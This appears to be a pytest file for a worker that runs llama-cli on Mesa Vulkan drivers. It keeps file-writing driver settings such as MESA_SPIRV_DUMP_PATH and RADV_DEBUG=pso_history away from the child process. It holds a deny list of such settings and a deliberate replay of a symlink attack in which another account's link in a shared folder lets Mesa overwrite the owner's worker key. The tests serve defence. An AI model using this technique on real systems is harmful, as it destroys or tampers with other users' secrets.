    "MESA_GLSL_CACHE_DISABLE": "switches the shader cache off",
    "MESA_GLSL_CACHE_MAX_SIZE": _CACHE_TUNING,
    "MESA_SHADER_CACHE_MAX_SIZE": _CACHE_TUNING,
    "MESA_SHADER_CACHE_SHOW_STATS": "prints cache counts to stderr",
    "MESA_DRICONF_EXECUTABLE_OVERRIDE": "picks which program's part of the checked ~/.drirc applies",
    "MESA_PROCESS_NAME": "the program name the checked ~/.drirc is matched against",
    "MESA_LOADER_DRIVER_OVERRIDE": "a driver name, looked up in the system's own (root's) folder",
    "MESA_LOG": "picks log outputs (stderr, syslog); a log file only through the held-back names",
    "MESA_LOG_LEVEL": "how much Mesa logs",
    "MESA_LOG_PREFIX": "how Mesa's log lines start",
    "MESA_GLSL_DISABLE_IO_OPT": "a shader compiler switch",
    "MESA_SPIRV_DEBUG": "shader compiler debug output to stderr",
    "MESA_SPIRV_FORCE_UNSTRUCTURED": "a shader compiler switch",
    "MESA_HW_ACCEL_SELECT": "which device (card or CPU) is picked; no file",
    "MESA_VK_DEVICE_SELECT_DEBUG": "lists the cards on stderr; the order is unchanged",
    "MESA_VK_ABORT_ON_DEVICE_LOSS": "stops llama-cli when the card is lost (the job fails)",
    "MESA_VK_DYNAMIC_ATTACHMENT_FEEDBACK_LOOP_ENABLE": _NO_FILE,
    "MESA_VK_ENABLE_SUBMIT_THREAD": _NO_FILE,
    "MESA_VK_IGNORE_CONFORMANCE_WARNING": _NO_FILE,
    "MESA_VK_MAX_TIMEOUT": _NO_FILE,
    "MESA_VK_VALIDATE_SHADER_BINARIES": _NO_FILE,
    "MESA_VK_VERSION_OVERRIDE": _NO_FILE,
    "MESA_VK_WSI_DEBUG": "window/display output, which llama-cli doesn't use",
    "MESA_VK_WSI_HEADLESS_SWAPCHAIN": "window/display output, which llama-cli doesn't use",
    "MESA_VK_WSI_PRESENT_MODE": "window/display output, which llama-cli doesn't use",
    "RADV_DEBUG": "flag list, mostly workarounds; one naming a flag that writes files is "
                  "held back whole (debug-flags-v1, tested below)",
    "RADV_PERFTEST": "flag list of optional features",
    "RADV_EXPERIMENTAL": "flag list of optional features",
    "RADV_FORCE_FAMILY": _NO_FILE,
    "RADV_FORCE_VRS": _NO_FILE,
    "RADV_TEX_ANISO": _NO_FILE,
    "RADV_QUEUE_DISABLE": _NO_FILE,
    "RADV_PROFILE_PSTATE": _NO_FILE,
    "RADV_PRINTF_BUFFER_SIZE": _NO_FILE,
    "RADV_CACHE_COUNTERS_BUFFER_SIZE": _CAPTURE_TUNING,
    "RADV_GPU_TRACEPOINT": "picks trace points; output only through MESA_GPU_TRACES (held back)",
    "RADV_THREAD_TRACE_BUFFER_SIZE": _CAPTURE_TUNING,
    "RADV_THREAD_TRACE_CACHE_COUNTERS": _CAPTURE_TUNING,
    "RADV_THREAD_TRACE_INSTRUCTION_TIMING": _CAPTURE_TUNING,
    "RADV_THREAD_TRACE_INSTRUCTION_TIMING_SE_MASK": _CAPTURE_TUNING,
    "RADV_THREAD_TRACE_QUEUE_EVENTS": _CAPTURE_TUNING,
    "RADV_RRA_TRACE_COPY_AFTER_BUILD": _CAPTURE_TUNING,
    "RADV_RRA_TRACE_HISTORY_SIZE": _CAPTURE_TUNING,
    "RADV_RRA_TRACE_RESOLUTION_SCALE": _CAPTURE_TUNING,
    "RADV_RRA_TRACE_VALIDATE": _CAPTURE_TUNING,
}
# Held back although no surveyed Vulkan driver has it: Mesa's OpenGL library reads it, and
# holding back an unused name costs nothing.
_HELD_BACK_NOT_IN_VULKAN = {"MESA_SHADER_READ_PATH"}


def _unreviewed(names) -> list[str]:
    checked = {*gpu_files.HELD_BACK, *gpu_files.CACHE_VARS, gpu_files.CACHE_OFF_VAR}
    return sorted(n for n in names
                  if n not in checked and n not in REVIEWED and n not in _STAGES
                  and not n.startswith(_NOT_SETTINGS_PREFIX))


def test_every_name_in_eight_mesa_releases_has_been_looked_at() -> None:
    """Fails when a new survey finds a name nobody has looked at: hold it back or review it."""
    assert _unreviewed(_SURVEY["names"]) == []


def test_every_held_back_or_reviewed_name_is_a_real_one() -> None:
    """A misspelled name would hold back (or excuse) nothing; each is in some release's driver."""
    names = set(_SURVEY["names"])
    assert sorted(gpu_files.HELD_BACK - names - _HELD_BACK_NOT_IN_VULKAN) == []
    assert sorted(set(REVIEWED) - names) == []
    assert not set(REVIEWED) & gpu_files.HELD_BACK
    assert all(REVIEWED.values())
    # "Not a setting" covers stage and primitive names only, never a name that is one.
    looked_at = {*gpu_files.HELD_BACK, *REVIEWED, *gpu_files.CACHE_VARS, gpu_files.CACHE_OFF_VAR}
    assert [n for n in looked_at if n in _STAGES or n.startswith(_NOT_SETTINGS_PREFIX)] == []


def test_the_survey_says_where_each_name_came_from() -> None:
    assert _SURVEY["format"] == "bnh-mesa-survey/2"
    releases = list(_SURVEY["packages"])
    assert releases == ["20.0.4", "21.2.6", "22.0.1", "23.2.1", "24.0.5", "25.0.3", "25.2.8",
                        "26.2.8"]
    for release, pkg in _SURVEY["packages"].items():
        assert pkg["deb"].startswith(f"mesa-vulkan-drivers_{release}-")
        assert len(pkg["sha256"]) == 64 and int(pkg["sha256"], 16) >= 0
        assert "libvulkan_radeon.so" in pkg["libraries"]
    for name, seen in _SURVEY["names"].items():
        assert seen and set(seen) <= set(releases), name
    # Why this pass exists: the older spelling is in what Ubuntu 22.04 and 24.04 shipped, and
    # not in the 25.2.8 the earlier list was made from.
    trigger = _SURVEY["names"]["RADV_THREAD_TRACE_TRIGGER"]
    assert "23.2.1" in trigger and "24.0.5" in trigger and "25.2.8" not in trigger
    assert _SURVEY["names"]["MESA_GPU_TRACEFILE"][-1] == "26.2.8"


def _installed_mesa_libs() -> list[Path]:
    return sorted(lib for g in _survey_tool().LIB_GLOBS for lib in _SYSTEM_LIBS.glob(g))


@pytest.mark.skipif(not _installed_mesa_libs(), reason="needs Mesa's Vulkan drivers")
def test_every_name_in_the_installed_drivers_has_been_looked_at() -> None:
    """The same check against whatever Mesa this machine has (CI's runner, a rig)."""
    tool = _survey_tool()
    names = set().union(*(tool.names_in(lib) for lib in _installed_mesa_libs()))
    assert names, "no setting names found: the reader is broken"
    assert _unreviewed(names) == []


def test_the_survey_reader_finds_names_after_binary_bytes(tmp_path: Path) -> None:
    """A plain split on NUL missed RADV_THREAD_TRACE_PIPELINE in 21.2.6."""
    lib = tmp_path / "libvulkan_test.so"
    lib.write_bytes(b"\x01T$xE1\x8fRADV_AFTER_BYTES\0MESA_PLAIN\0xMESA_INSIDE_A_WORD\0"
                    b"RADV_no_lower\0 MESA_AFTER_SPACE\0MESA_NOT_ENDED")
    assert _survey_tool().names_in(lib) == {"RADV_AFTER_BYTES", "MESA_PLAIN", "MESA_AFTER_SPACE"}


def test_the_survey_tool_records_packages_and_releases(tmp_path: Path) -> None:
    debs = _folder(tmp_path / "debs")
    for release, text in (("24.0.5", b"RADV_OLD\0MESA_BOTH\0"), ("25.2.8", b"MESA_BOTH\0")):
        (debs / f"mesa-vulkan-drivers_{release}-1_amd64.deb").write_bytes(release.encode())
        lib_dir = tmp_path / "x" / release / "usr/lib/x86_64-linux-gnu"
        lib_dir.mkdir(parents=True)
        (lib_dir / "libvulkan_radeon.so").write_bytes(text)
        (lib_dir / "libunrelated.so").write_bytes(b"MESA_NOT_A_DRIVER\0")
    # Mesa's own layers are loaded into llama-cli too (device select is an implicit layer).
    layer = tmp_path / "x/25.2.8/usr/lib/x86_64-linux-gnu/libVkLayer_MESA_device_select.so"
    layer.write_bytes(b"MESA_IN_LAYER\0")
    out = _survey_tool().survey(debs, tmp_path / "x")
    assert out["names"] == {"MESA_BOTH": ["24.0.5", "25.2.8"], "MESA_IN_LAYER": ["25.2.8"],
                            "RADV_OLD": ["24.0.5"]}
    assert out["packages"]["24.0.5"]["libraries"] == ["libvulkan_radeon.so"]
    assert len(out["packages"]["25.2.8"]["sha256"]) == 64


_OTHER_RELEASE_NAMES = ("RADV_THREAD_TRACE", "RADV_THREAD_TRACE_TRIGGER",
                        "RADV_THREAD_TRACE_PIPELINE", "RADV_TRACE_FILE",
                        "RADV_SECURE_COMPILE_THREADS", "RADV_BVH_STATS_FILE",
                        "MESA_LOG_FILE_AUTO", "MESA_GPU_TRACES", "MESA_GPU_TRACEFILE")


@pytest.mark.parametrize("name", _OTHER_RELEASE_NAMES)
def test_other_releases_write_settings_never_reach_llama_cli(name: str) -> None:
    """On 0.5.179 each of these reached llama-cli: Mesa 25.2.8 doesn't read them, the Mesa
    releases Ubuntu 20.04-24.04 shipped (or 26.x) do."""
    env = {name: "/tmp/shared/x", "PATH": "/bin", "RADV_PERFTEST": "x"}
    child = llm_runner.child_env(llm_runner.config_from_env({}), env)
    assert name not in child and child["RADV_PERFTEST"] == "x"
    assert gpu_files.held_back(env) == [name]
    assert gpu_files.held_back_rule(name) == "gpu-writes-v1"


def test_an_older_release_trigger_file_is_noted_at_start_not_refused(
        rig: dict[str, Path], monkeypatch: pytest.MonkeyPatch, base: Path) -> None:
    monkeypatch.setenv("RADV_THREAD_TRACE_TRIGGER", str(base / "shared" / "trigger"))
    assert demo_worker.run_file_notes() == [
        "RADV_THREAD_TRACE_TRIGGER is set but is never passed to llama-cli (gpu-writes-v1)."]
    assert _executor().available()[0]
    assert _executor().execute(PAYLOAD) == "The Salty Hoe"


def test_a_write_setting_is_noted_at_start_not_refused(
        rig: dict[str, Path], monkeypatch: pytest.MonkeyPatch, base: Path) -> None:
    monkeypatch.setenv("MESA_SPIRV_DUMP_PATH", str(_folder(base / "shared", 0o777)))
    assert demo_worker.run_file_notes() == [
        "MESA_SPIRV_DUMP_PATH is set but is never passed to llama-cli (gpu-writes-v1)."]
    assert _executor().available()[0]
    assert _executor().execute(PAYLOAD) == "The Salty Hoe"


def test_the_command_line_check_notes_write_settings(
        base: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]) -> None:
    for name in (*gpu_files.DRIVER_VARS, *gpu_files.CACHE_VARS, *gpu_files.HELD_BACK):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setenv("HOME", str(_folder(base / "home", 0o700)))
    monkeypatch.setenv("MESA_LOG_FILE", "/tmp/mesa.log")
    monkeypatch.setenv("MESA_SPIRV_READ_PATH", "/x")
    assert gpu_files.main([]) == 0
    out = capsys.readouterr().out
    assert "note (gpu-writes-v1): MESA_LOG_FILE is set but is never passed" in out
    assert "note (gpu-files-v1): MESA_SPIRV_READ_PATH is set but is never passed" in out


# A tiny compute shader (glslangValidator -V of `layout(local_size_x=1) in; void main(){}`).
SPIRV_HEX = (
    "03022307000001000b0008000a0000000000000011000200010000000b00060001000000474c534c"
    "2e7374642e343530000000000e00030000000000010000000f00050005000000040000006d61696e"
    "000000001000060004000000110000000100000001000000010000000300030002000000c2010000"
    "05000400040000006d61696e0000000047000400090000000b000000190000001300020002000000"
    "21000300030000000200000015000400060000002000000000000000170004000700000006000000"
    "030000002b0004000600000008000000010000002c00060007000000090000000800000008000000"
    "080000003600050002000000040000000000000003000000f800020005000000fd00010038000100"
)

# Stand-in llama-cli that builds one compute pipeline, as llama.cpp does on every start, then
# answers. With MESA_SPIRV_DUMP_PATH set, Mesa saves the program as <folder>/spirv-0.spirv.
STAND_IN_PIPELINE = """#!{python}
import ctypes as C, sys
vk = C.CDLL("libvulkan.so.1")
P, U32, U64 = C.c_void_p, C.c_uint32, C.c_uint64
def S(*fields):
    return type("S", (C.Structure,), {{"_fields_": [("s", C.c_int), ("n", P), ("f", U32)] +
                                       [("x%d" % i, t) for i, t in enumerate(fields)]}})
Inst = S(P, U32, P, U32, P)
Queue = S(U32, U32, C.POINTER(C.c_float))
Dev = S(U32, C.POINTER(Queue), U32, P, U32, P, P)
Module = S(C.c_size_t, P)
Layout = S(U32, P, U32, P)
Stage = S(U32, U64, C.c_char_p, P)
Pipe = S(Stage, U64, U64, C.c_int32)
spv = bytes.fromhex("{spirv}")
inst = P()
assert vk.vkCreateInstance(C.byref(Inst(1, None, 0, None, 0, None, 0, None)), None,
                           C.byref(inst)) == 0
n = U32(8)
devs = (P * 8)()
vk.vkEnumeratePhysicalDevices(inst, C.byref(n), devs)
prio = C.c_float(1.0)
dev = P()
assert vk.vkCreateDevice(P(devs[0]), C.byref(Dev(3, None, 0, 1, C.pointer(Queue(
    2, None, 0, 0, 1, C.pointer(prio))), 0, None, 0, None, None)), None, C.byref(dev)) == 0
code = C.create_string_buffer(spv, len(spv))
mod, lay, pipe = U64(), U64(), U64()
assert vk.vkCreateShaderModule(dev, C.byref(Module(16, None, 0, len(spv), C.cast(code, P))),
                               None, C.byref(mod)) == 0
assert vk.vkCreatePipelineLayout(dev, C.byref(Layout(30, None, 0, 0, None, 0, None)), None,
                                 C.byref(lay)) == 0
assert vk.vkCreateComputePipelines(dev, U64(0), 1, C.byref(Pipe(29, None, 0, Stage(
    18, None, 0, 0x20, mod.value, b"main", None), lay.value, 0, -1)), None, C.byref(pipe)) == 0
print("ANSWER to: " + open(sys.argv[sys.argv.index("-f") + 1]).read())
"""

_LVP = Path("/usr/share/vulkan/icd.d/lvp_icd.json")
KEY_TEXT = '{"worker_id": "rig-1", "key": "the owner\'s worker key"}'


@pytest.fixture
def writes_rig() -> Iterator[dict[str, Path]]:
    """A safe HOME, the owner's worker key in a 0700 folder, and a shared (777) dump folder
    where another account has put a link named like Mesa's first dump file to that key."""
    if not (_LOADER and _LVP.is_file()):
        pytest.skip("needs the Vulkan loader and Mesa's lavapipe driver (mesa-vulkan-drivers)")
    base = Path(tempfile.mkdtemp(prefix="bnh-gpuwrites-", dir="/tmp"))
    try:
        base.chmod(0o755)
        shared = _folder(base / "shared", 0o777)
        keys = _folder(base / "keys", 0o700)
        key = keys / "worker_key.json"
        key.write_text(KEY_TEXT)
        key.chmod(0o600)
        home = _folder(base / "home", 0o700)
        tmp = _folder(base / "tmp", 0o700)
        cli = base / "llama-cli"
        cli.write_text(STAND_IN_PIPELINE.format(python=sys.executable, spirv="".join(SPIRV_HEX)))
        cli.chmod(0o755)
        model = base / "model.gguf"
        model.write_bytes(b"x")
        link = shared / "spirv-0.spirv"
        if ROOT and _SU:  # the other account is the real `nobody`
            subprocess.run([_SU, "-s", "/bin/sh", "nobody", "-c", f"ln -s {key} {link}"],
                           check=True, timeout=30)
        else:
            link.symlink_to(key)
        yield {"cli": cli, "model": model, "home": home, "tmp": tmp, "key": key,
               "shared": shared, "link": link}
    finally:
        shutil.rmtree(base, ignore_errors=True)


def _writes_env(r: dict[str, Path]) -> dict[str, str]:
    return {**_home_env(r), "MESA_SPIRV_DUMP_PATH": str(r["shared"])}


def test_the_old_dump_hole_replayed_with_the_real_driver(writes_rig: dict[str, Path]) -> None:
    """Passes on purpose (as before 0.5.179): llama-cli given MESA_SPIRV_DUMP_PATH, and Mesa
    writes its GPU program through another account's link over the owner's worker key."""
    r = writes_rig
    assert gpu_files.problems(_writes_env(r)) == []  # nothing for the file rules to see
    prompt = r["tmp"] / "prompt.txt"
    prompt.write_text("the REAL hidden-test prompt")
    out = subprocess.run([str(r["cli"]), "-f", str(prompt)], cwd=r["tmp"], env=_writes_env(r),
                         capture_output=True, text=True, timeout=60, check=True).stdout
    assert out.startswith("ANSWER to: the REAL hidden-test prompt"), out
    data = r["key"].read_bytes()
    assert data[:4] == bytes.fromhex("03022307") and KEY_TEXT.encode() not in data
    if ROOT and _SU:
        assert r["link"].lstat().st_uid == 65534


def test_the_real_driver_dump_attack_finds_nothing_to_write(
        writes_rig: dict[str, Path]) -> None:
    r = writes_rig
    out = llm_runner.run(str(r["cli"]), r["model"], "the REAL hidden-test prompt", max_tokens=1,
                         seed=1, timeout_s=60, config=llm_runner.config_from_env({}),
                         env=_writes_env(r))
    assert out.startswith("ANSWER to: the REAL hidden-test prompt"), out
    assert r["key"].read_text() == KEY_TEXT
    assert [p.name for p in r["shared"].iterdir()] == ["spirv-0.spirv"]  # only the link


# -- debug-flags-v1: debug flag lists that name a flag which writes files ----------------------

@pytest.mark.parametrize("value, flags", [
    ("pso_history", ["pso_history"]),            # /tmp/radv_pso_history.log, Mesa 25.2.8+
    ("hang", ["hang"]),                          # 26.2.8: /tmp/radv_bo_history.log
    ("nodcc,hang", ["hang"]),
    ("nodcc hang", ["hang"]),                    # Mesa splits on spaces too
    (" , hang , ", ["hang"]),
    ("all", ["dump_trap_handler", "dumpibs", "hang", "pso_history"]),  # Mesa: every flag
    ("nodcc,all", ["dump_trap_handler", "dumpibs", "hang", "pso_history"]),
    ("HANG", ["hang"]),                          # Mesa ignores it; held back anyway, to be safe
    ("nodcc;hang", ["hang"]),
    ("nodcc\thang", ["hang"]),
    ("dumpibs,dump_trap_handler", ["dump_trap_handler", "dumpibs"]),
    ("nodcc,zerovram", []),
    ("hangs,nohang,pso_history_off,shaders", []),  # whole flags only, as Mesa reads them
    ("", []),
])
def test_write_flags_are_read_like_mesa_or_stricter(value: str, flags: list[str]) -> None:
    assert gpu_files.write_flags("RADV_DEBUG", value) == flags
    env = {"RADV_DEBUG": value, "PATH": "/bin"}
    child = llm_runner.child_env(llm_runner.config_from_env({}), env)
    assert ("RADV_DEBUG" in child) is (not flags)
    assert gpu_files.held_back(env) == (["RADV_DEBUG"] if flags else [])


def test_a_flag_list_with_a_write_flag_never_reaches_llama_cli() -> None:
    """On 0.5.181 `RADV_DEBUG=pso_history` (or `hang`, or `all`) reached llama-cli."""
    env = {"RADV_DEBUG": "nodcc,pso_history", "RADV_PERFTEST": "sam", "PATH": "/bin"}
    child = llm_runner.child_env(llm_runner.config_from_env({"LLM_VK_DEVICE": "0"}), env)
    assert "RADV_DEBUG" not in child
    assert child["RADV_PERFTEST"] == "sam" and child["GGML_VK_VISIBLE_DEVICES"] == "0"
    assert gpu_files.held_back_rule("RADV_DEBUG", env) == \
        "debug-flags-v1: pso_history writes files"
    assert gpu_files.held_back_rule("RADV_DEBUG", {"RADV_DEBUG": "hang,dumpibs"}) == \
        "debug-flags-v1: dumpibs, hang write files"


def test_a_flag_list_without_one_passes_untouched() -> None:
    """Nothing is rewritten: a list is passed as it is, or not at all."""
    value = "nodcc, zerovram,nofastclears"
    child = llm_runner.child_env(llm_runner.config_from_env({}), {"RADV_DEBUG": value})
    assert child["RADV_DEBUG"] == value
    assert gpu_files.withheld({"RADV_DEBUG": value}) == gpu_files.HELD_BACK


def test_only_flag_lists_are_read_for_flags() -> None:
    assert set(gpu_files.WRITE_FLAGS) == {"RADV_DEBUG"}
    assert not set(gpu_files.WRITE_FLAGS) & gpu_files.HELD_BACK
    # Another setting holding the same words is not a flag list this rule reads.
    assert gpu_files.write_flags("RADV_PERFTEST", "hang,all") == []
    child = llm_runner.child_env(llm_runner.config_from_env({}), {"RADV_PERFTEST": "all"})
    assert child["RADV_PERFTEST"] == "all"


def test_a_write_flag_is_noted_at_start_not_refused(
        rig: dict[str, Path], monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("RADV_DEBUG", "nodcc,pso_history")
    assert demo_worker.run_file_notes() == [
        ("RADV_DEBUG is set but is never passed to llama-cli "
         "(debug-flags-v1: pso_history writes files).")]
    assert _executor().available()[0]
    assert _executor().execute(PAYLOAD) == "The Salty Hoe"
    # A list with no such flag is no news at start.
    monkeypatch.setenv("RADV_DEBUG", "nodcc")
    assert demo_worker.run_file_notes() == []


def test_the_real_runner_hands_llama_cli_no_write_flags(
        rig: dict[str, Path], monkeypatch: pytest.MonkeyPatch) -> None:
    """Through the real worker path: the stand-in llama-cli says what RADV_DEBUG it got."""
    cli = Path(os.environ["LLAMA_CLI"])
    cli.write_text("#!/bin/sh\necho \"RADV_DEBUG=${RADV_DEBUG-unset}\"\n")
    for value, seen in (("pso_history", "unset"), ("nodcc,hang", "unset"), ("all", "unset"),
                        ("nodcc,zerovram", "nodcc,zerovram")):
        monkeypatch.setenv("RADV_DEBUG", value)
        assert _executor().execute(PAYLOAD) == f"RADV_DEBUG={seen}", value


def test_the_command_line_check_names_the_flags(
        base: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]) -> None:
    for name in (*gpu_files.DRIVER_VARS, *gpu_files.CACHE_VARS, *gpu_files.HELD_BACK):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setenv("HOME", str(_home(base)))
    monkeypatch.setenv("RADV_DEBUG", "all")
    assert gpu_files.main([]) == 0
    out = capsys.readouterr().out
    assert ("note (debug-flags-v1: dump_trap_handler, dumpibs, hang, pso_history write files): "
            "RADV_DEBUG is set but is never passed to llama-cli.") in out
    monkeypatch.setenv("RADV_DEBUG", "nodcc")
    assert gpu_files.main([]) == 0
    assert "RADV_DEBUG" not in capsys.readouterr().out


def test_every_write_flag_and_the_files_it_writes_are_in_the_drivers() -> None:
    """The flags (and the fixed /tmp names) are whole strings in the RADV releases Ubuntu
    ships, so a misspelled flag can't hold back nothing (`evidence` in the survey)."""
    evidence = _SURVEY["evidence"]
    for flag in gpu_files.WRITE_FLAGS["RADV_DEBUG"]:
        assert evidence[flag], flag
    # pso_history and its fixed name in /tmp: the Mesa Ubuntu 24.04 ships today, and 26.2.
    assert evidence["pso_history"] == evidence["/tmp/radv_pso_history.log"] == ["25.2.8", "26.2.8"]
    # hang: a dump folder under HOME since 21.2, and a BO log in /tmp in 26.2.
    assert evidence["hang"][0] == evidence["%s/radv_dumps_%d_%s"][0] == "21.2.6"
    assert evidence["/tmp/radv_bo_history.log"] == ["26.2.8"]
    assert evidence["dump_trap_handler"] == evidence["%s/trap_handler.log"]
    assert set(evidence) == set(_survey_tool().EVIDENCE)


def test_the_survey_tool_finds_whole_strings_only(tmp_path: Path) -> None:
    lib = tmp_path / "libvulkan_radeon.so"
    lib.write_bytes(b"\0nohang\0hangs\0changes\0pso_history\0/tmp/radv_pso_history.log\0hang")
    assert _survey_tool().strings_in(lib) == {"pso_history", "/tmp/radv_pso_history.log"}
    lib.write_bytes(b"x\0hang\0")
    assert _survey_tool().strings_in(lib) == {"hang"}


_CAPTURE = ("a capture named from the time; written only with a capture switch "
            "(MESA_VK_TRACE*, RADV_THREAD_TRACE*), all held back (gpu-writes-v1)")
# Every name in /tmp the surveyed RADV drivers have, and why each is no longer a way in.
TMP_NAMES_LOOKED_AT = {
    "/tmp/%s_%04d.%02d.%02d_%02d.%02d.%02d%s.rgp": _CAPTURE,
    "/tmp/%s_%04d.%02d.%02d_%02d.%02d.%02d.rgp": _CAPTURE,
    "/tmp/%s_%04d.%02d.%02d_%02d.%02d.%02d.ctxroll": _CAPTURE,
    "/tmp/%s_%04d.%02d.%02d_%02d.%02d.%02d.gamma": _CAPTURE + "; saved beside the RRA one",
    "/tmp/%s_%04d.%02d.%02d_%02d.%02d.%02d.rmv": _CAPTURE,
    "/tmp/%s_%04d.%02d.%02d_%02d.%02d.%02d.rra": _CAPTURE,
    "/tmp/fileXXXXXX": "the XXXXXX is filled in fresh each time (mkstemp): nothing to plant",
    "/tmp/mesa_%s_%d_XXXXXX.log": "MESA_LOG_FILE_AUTO's log, held back (gpu-writes-v1)",
    "/tmp/radv_client_%s_%u": "RADV_SECURE_COMPILE_THREADS (20.0), held back (gpu-writes-v1)",
    "/tmp/radv_server_%s_%u": "RADV_SECURE_COMPILE_THREADS (20.0), held back (gpu-writes-v1)",
    "/tmp/radv_bo_history.log": "RADV_DEBUG=hang (26.2), held back (debug-flags-v1)",
    "/tmp/radv_pso_history.log": "RADV_DEBUG=pso_history (25.2+), held back (debug-flags-v1)",
    "/tmp/xdg-runtime-mesa-%ld": "26.2: shared-memory fallback, used only when memfd_create "
                                 "fails and XDG_RUNTIME_DIR is unset; Mesa refuses the folder "
                                 "unless it is a folder owned by this account, and the file "
                                 "in it is mkostemp's (fresh name, owner-only) (tmp-folder-v1)",
}
# Seen, not settled yet: listed so the test stays honest about it (a later pass's lead).
TMP_NAMES_OPEN: dict[str, str] = {}
# tmp-folder-v1: a fixed folder name in /tmp is only safe because Mesa checks who owns it.
# Every release that has the name must also have the check's messages and try memfd first.
_FIXED_TMP_FOLDER = "/tmp/xdg-runtime-mesa-%ld"
_FOLDER_GUARDS = ("%s: %s exists but has wrong owner", "%s: %s exists but is not a directory",
                  "memfd_create")


def _tmp_folder_without_guard(evidence: dict[str, list[str]]) -> list[str]:
    """Releases with Mesa's fixed /tmp folder name but without its owner check (or memfd)."""
    return sorted(r for r in evidence.get(_FIXED_TMP_FOLDER, [])
                  if any(r not in evidence.get(guard, []) for guard in _FOLDER_GUARDS))


def _unlooked_tmp_names(names) -> list[str]:
    return sorted(set(names) - set(TMP_NAMES_LOOKED_AT) - set(TMP_NAMES_OPEN))


def test_every_fixed_name_in_tmp_in_eight_radv_releases_has_been_looked_at() -> None:
    """Fails when a new survey finds a /tmp name in RADV nobody has looked at."""
    names = _SURVEY["radv_tmp_names"]
    assert _unlooked_tmp_names(names) == []
    assert sorted(set(TMP_NAMES_LOOKED_AT) | set(TMP_NAMES_OPEN)) == sorted(names)
    assert all(TMP_NAMES_LOOKED_AT.values()) and all(TMP_NAMES_OPEN.values())


@pytest.mark.skipif(not (_SYSTEM_LIBS / "libvulkan_radeon.so").is_file(),
                    reason="needs Mesa's RADV driver")
def test_every_name_in_tmp_in_the_installed_radv_has_been_looked_at() -> None:
    """The same check against whatever Mesa this machine has (CI's runner, a rig)."""
    names = _survey_tool().tmp_names_in(_SYSTEM_LIBS / "libvulkan_radeon.so")
    assert names, "no /tmp names found: the reader is broken"
    assert _unlooked_tmp_names(names) == []


def test_mesas_fixed_folder_in_tmp_comes_with_its_owner_check() -> None:
    """tmp-folder-v1: /tmp/xdg-runtime-mesa-<uid> is a fixed name another account could make
    first. It is safe only because Mesa (26.2) refuses it unless it is a folder this account
    owns, and only reaches it when memfd_create fails. A release with the name but without
    those messages fails here."""
    evidence = _SURVEY["evidence"]
    assert evidence[_FIXED_TMP_FOLDER] == ["26.2.8"]
    assert _tmp_folder_without_guard(evidence) == []
    # Before 26.2 the RADV driver doesn't read XDG_RUNTIME_DIR at all: memfd only (22.0+).
    assert evidence["XDG_RUNTIME_DIR"] == evidence["%s/mesa-shared-%s-XXXXXX"] == ["26.2.8"]
    assert evidence["memfd_create"] == ["22.0.1", "23.2.1", "24.0.5", "25.0.3", "25.2.8",
                                        "26.2.8"]


def test_a_fixed_tmp_folder_without_the_owner_check_is_caught() -> None:
    ok = {_FIXED_TMP_FOLDER: ["26.2.8"], **{g: ["26.2.8"] for g in _FOLDER_GUARDS}}
    assert _tmp_folder_without_guard(ok) == []
    assert _tmp_folder_without_guard({}) == []
    for guard in _FOLDER_GUARDS:
        assert _tmp_folder_without_guard({**ok, guard: []}) == ["26.2.8"], guard
        assert _tmp_folder_without_guard({**ok, guard: ["25.2.8"]}) == ["26.2.8"], guard
    two = {_FIXED_TMP_FOLDER: ["26.2.8", "27.0.1"], **{g: ["26.2.8"] for g in _FOLDER_GUARDS}}
    assert _tmp_folder_without_guard(two) == ["27.0.1"]


@pytest.mark.skipif(not (_SYSTEM_LIBS / "libvulkan_radeon.so").is_file(),
                    reason="needs Mesa's RADV driver")
def test_the_installed_radv_checks_its_tmp_folder_if_it_has_one() -> None:
    """The same rule against the Mesa on this machine (CI's runner, a rig)."""
    lib = _SYSTEM_LIBS / "libvulkan_radeon.so"
    found = _survey_tool().strings_in(lib, (_FIXED_TMP_FOLDER, *_FOLDER_GUARDS))
    evidence = {s: ["installed"] for s in found}
    assert _tmp_folder_without_guard(evidence) == []


def test_the_survey_tool_finds_the_folder_check_strings(tmp_path: Path) -> None:
    lib = tmp_path / "libvulkan_radeon.so"
    lib.write_bytes(b"\0/tmp/xdg-runtime-mesa-%ld\0%s: %s exists but has wrong owner\0"
                    b"memfd_create\0XDG_RUNTIME_DIRS\0")
    assert _survey_tool().strings_in(lib) == {
        "/tmp/xdg-runtime-mesa-%ld", "%s: %s exists but has wrong owner", "memfd_create"}


def test_the_survey_tool_finds_tmp_names_after_binary_bytes(tmp_path: Path) -> None:
    lib = tmp_path / "libvulkan_radeon.so"
    lib.write_bytes(b"\x01\x8f/tmp/after_bytes_%u\0x/tmp/inside\0\0/tmp/plain.log\0/tmp/unended")
    assert _survey_tool().tmp_names_in(lib) == {"/tmp/after_bytes_%u", "/tmp/plain.log"}


# -- runtime-dir-v1: XDG_RUNTIME_DIR only when it is a private folder of this account --------

def _runtime(env_value: str) -> tuple[dict[str, str], list[str]]:
    """What llama-cli gets and what the start-up note lists for this XDG_RUNTIME_DIR."""
    env = {"PATH": "/bin", gpu_files.RUNTIME_VAR: env_value}
    return llm_runner.child_env(llm_runner.config_from_env({}), env), gpu_files.held_back(env)


def test_a_private_runtime_folder_passes_unchanged(base: Path) -> None:
    folder = _folder(base / "run-user", 0o700)
    child, held = _runtime(str(folder))
    assert child["XDG_RUNTIME_DIR"] == str(folder) and held == []
    assert gpu_files.runtime_dir_problem(str(folder)) is None


@pytest.mark.parametrize("mode", [0o777, 0o1777, 0o755, 0o750, 0o710, 0o701, 0o720])
def test_a_runtime_folder_others_can_use_is_held_back(base: Path, mode: int) -> None:
    folder = _folder(base / "shared", mode)
    child, held = _runtime(str(folder))
    assert "XDG_RUNTIME_DIR" not in child and held == ["XDG_RUNTIME_DIR"]
    rule = gpu_files.held_back_rule("XDG_RUNTIME_DIR", {"XDG_RUNTIME_DIR": str(folder)})
    assert rule == (f"runtime-dir-v1: {folder} is open to other accounts (mode {mode:o}); "
                    f"it must be mode 700")


@pytest.mark.parametrize("value, text", [
    ("run/user/1000", "is not a full path"),
    ("/no/such/runtime-folder", "can't be checked"),
])
def test_a_runtime_folder_that_is_not_one_is_held_back(value: str, text: str) -> None:
    child, held = _runtime(value)
    assert "XDG_RUNTIME_DIR" not in child and held == ["XDG_RUNTIME_DIR"]
